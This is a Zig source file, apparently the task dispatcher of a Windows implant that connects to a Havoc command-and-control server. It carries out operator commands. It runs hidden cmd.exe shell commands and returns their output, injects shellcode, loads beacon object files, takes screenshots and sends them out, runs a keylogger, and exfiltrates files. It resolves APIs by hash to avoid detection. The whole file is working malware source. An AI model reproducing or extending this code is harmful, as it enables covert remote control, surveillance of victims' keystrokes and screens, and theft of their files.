const std = @import("std");
const common = @import("../common.zig");
const defs = @import("../definitions/definitions.zig");
const resolver = @import("../resolver.zig");
const processes = @import("processes.zig");
const spy = @import("spy.zig");
const injector = @import("injector.zig");
const coff_loader = @import("coff_loader.zig");
const crypto = @import("../storage/crypto.zig");
const stegano = @import("../storage/stegano.zig");
const havoc = @import("../network/havoc.zig");
const dbg = common.dbg;

const CMD_GOODBYE = "goodbye";
const SCREENSHOT_FILENAME = "screenshot.bmp";
const GENERIC_READ = 0x80000000;
const FILE_SHARE_READ = 1;
const OPEN_EXISTING = 3;
const FILE_ATTRIBUTE_NORMAL = 128;

pub const TaskId = enum(u8) {
    SYS_SLEEP = 0x01,
    SYS_DIE = 0x02,
    SYS_INFO = 0x03,
    PROC_LIST = 0x10,
    PROC_KILL = 0x11,
    PROC_SPAWN = 0x12,
    FS_LS = 0x20,
    FS_DOWNLOAD = 0x21,
    FS_UPLOAD = 0x22,
    INJ_SHELLCODE = 0x30,
    INJ_REMOTE = 0x31,
    INJ_BOF = 0x32,
    PEX_SCREENSHOT = 0x40,
    PEX_KEYLOG = 0x41,
    _,
};

pub const TaskPacket = struct {
    task_id: TaskId,
    args: []const u8,
};

fn getPackerData(args: []const u8) []const u8 {
    if (args.len < 4) return args;
    const inner_size = std.mem.readInt(u32, args[0..4], .little);
    if (inner_size + 4 <= args.len) {
        return args[4 .. 4 + inner_size];
    }
    return args;
}

pub fn DispatchTask(allocator: std.mem.Allocator, packet: TaskPacket) void {
    dbg(">>> Agent received command: {s} (ID: 0x{X}) <<<", .{ @tagName(packet.task_id), @intFromEnum(packet.task_id) });
    dbg("Dispatching Task: {s} (Args len: {d})", .{ @tagName(packet.task_id), packet.args.len });

    switch (packet.task_id) {
        .PROC_LIST => {
            dbg("Executing Process Listing...", .{});
            processes.listProcesses(allocator) catch |err| {
                dbg("Process listing failed: {any}", .{err});
                return;
            };
        },
        .PROC_SPAWN => {
            var cmd_to_run = getPackerData(packet.args);
            cmd_to_run = std.mem.trim(u8, cmd_to_run, "\x00");
            
            if (std.mem.eql(u8, cmd_to_run, CMD_GOODBYE)) {
                const p_ep: defs.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_EXITPROCESS) orelse return);
                p_ep(0);
                return;
            }

            dbg("Executing Shell Command: {s}", .{cmd_to_run});

            const p_create_pipe: defs.KERNEL32.CREATE_PIPE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEPIPE) orelse return);
            const p_set_handle_info: defs.KERNEL32.SET_HANDLE_INFO = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_SETHANDLEINFORMATION) orelse return);
            const p_create_process: defs.KERNEL32.CREATE_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEPROCESSW) orelse return);
            const p_read_file: defs.KERNEL32.READ_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_READFILE) orelse return);
            const p_close_handle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return);

            var h_read: ?common.HANDLE = null;
            var h_write: ?common.HANDLE = null;

            if (p_create_pipe(@ptrCast(&h_read), @ptrCast(&h_write), null, 0) == 0) return;
            // Immediate cleanup on error
            errdefer {
                if (h_read) |h| _ = p_close_handle(h);
                if (h_write) |h| _ = p_close_handle(h);
            }

            _ = p_set_handle_info(h_write.?, defs.PROCESS.HANDLE_FLAG_INHERIT, defs.PROCESS.HANDLE_FLAG_INHERIT);

            var si = std.mem.zeroes(defs.PROCESS.STARTUPINFOW);
            si.cb = @sizeOf(defs.PROCESS.STARTUPINFOW);
            si.hStdError = h_write;
            si.hStdOutput = h_write;
            si.dwFlags = defs.PROCESS.STARTF_USESTDHANDLES;

            var pi = std.mem.zeroes(defs.PROCESS.PROCESS_INFORMATION);
            var cmd_buf: [1024]u16 = undefined;
            const cmd_prefix = std.unicode.utf8ToUtf16LeStringLiteral("cmd.exe /c ");
            std.mem.copyForwards(u16, &cmd_buf, cmd_prefix);
            
            var utf16_args: [512]u16 = undefined;
            const args_len = std.unicode.utf8ToUtf16Le(utf16_args[0..], cmd_to_run) catch 0;
            
            std.mem.copyForwards(u16, cmd_buf[cmd_prefix.len..], utf16_args[0..args_len]);
            cmd_buf[cmd_prefix.len + args_len] = 0;

            if (p_create_process(null, @ptrCast(&cmd_buf), null, null, true, defs.PROCESS.CREATE_NO_WINDOW, null, null, &si, &pi) == 0) {
                _ = p_close_handle(h_read.?);
                _ = p_close_handle(h_write.?);
                return;
            }
            
            // Close process/thread handles and write end of pipe in the agent
            _ = p_close_handle(pi.hProcess.?);
            _ = p_close_handle(pi.hThread.?);
            _ = p_close_handle(h_write.?);
            
            // Ensure read end is closed eventually
            defer _ = p_close_handle(h_read.?);

            var full_output = std.ArrayList(u8).empty;
            defer full_output.deinit(allocator);
            var buffer: [4096]u8 = undefined;
            var bytes_read: u32 = 0;
            while (p_read_file(h_read.?, &buffer, @sizeOf(@TypeOf(buffer)), &bytes_read, null) != 0 and bytes_read > 0) {
                full_output.appendSlice(allocator, buffer[0..bytes_read]) catch break;
            }
            havoc.reportTaskOutput(allocator, @intFromEnum(packet.task_id), full_output.items) catch {};
        },
        .INJ_SHELLCODE => {
            const payload = getPackerData(packet.args);
            injector.executeViaHeap(payload);
        },
        .INJ_BOF => {
            const bof_data = getPackerData(packet.args);
            coff_loader.LoadAndExecuteBOF(allocator, bof_data) catch |err| {
                dbg("Failed to load and execute BOF: {any}", .{err});
            };
        },
        .PEX_SCREENSHOT => {
            dbg("Taking Screenshot...", .{});
            spy.takeScreenshot() catch |err| {
                dbg("Screen capture failed: {any}", .{err});
                return;
            };

            const p_create_file: defs.KERNEL32.CREATE_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEFILEW) orelse return);
            const p_get_file_size: defs.KERNEL32.GET_FILE_SIZE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETFILESIZE) orelse return);
            const p_read_file: defs.KERNEL32.READ_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_READFILE) orelse return);
            const p_close_handle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return);
            const p_delete_file: defs.KERNEL32.DELETE_FILEW = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_DELETEFILEW) orelse return);

            const filename = std.unicode.utf8ToUtf16LeStringLiteral(SCREENSHOT_FILENAME);
            const h_file = p_create_file(filename, GENERIC_READ, FILE_SHARE_READ, null, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, null);

            if (@intFromPtr(h_file) == 0xFFFFFFFFFFFFFFFF) return;

            defer {
                _ = p_close_handle(h_file);
                _ = p_delete_file(filename);
            }

            const size = p_get_file_size(h_file, null);
            if (size == 0xFFFFFFFF) return;

            const img_buf = allocator.alloc(u8, size) catch return;
            defer allocator.free(img_buf);

            var bytes_read: u32 = 0;
            if (p_read_file(h_file, img_buf.ptr, size, &bytes_read, null) != 0) {
                havoc.reportTaskOutput(allocator, @intFromEnum(packet.task_id), img_buf) catch {};
            }
        },
        .PEX_KEYLOG => {
            var duration: u32 = 30;
            const dur_data = getPackerData(packet.args);
            if (dur_data.len > 0) {
                const trimmed = std.mem.trim(u8, dur_data, "\x00");
                duration = std.fmt.parseInt(u32, trimmed, 10) catch 30;
            }
            spy.startKeylogger(allocator, duration) catch |err| {
                dbg("Keylogger failed: {any}", .{err});
            };
        },
        .FS_DOWNLOAD => {
            const file_path = getPackerData(packet.args);
            const trimmed_path = std.mem.trim(u8, file_path, "\x00");
            dbg("Starting exfiltration for path: {s}", .{trimmed_path});
            
            const exfil = @import("../network/exfil.zig");
            exfil.startExfiltration(allocator, trimmed_path) catch |err| {
                dbg("Exfiltration failed: {any}", .{err});
                const err_msg = std.fmt.allocPrint(allocator, "Exfiltration failed: {any}", .{err}) catch return;
                defer allocator.free(err_msg);
                havoc.reportTaskOutput(allocator, @intFromEnum(packet.task_id), err_msg) catch {};
            };
        },
        .SYS_DIE => {
            const p_ep: defs.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_EXITPROCESS) orelse return);
            p_ep(0);
        },
        else => {
            dbg("Task type 0x{X} not implemented yet.", .{@intFromEnum(packet.task_id)});
        },
    }
}
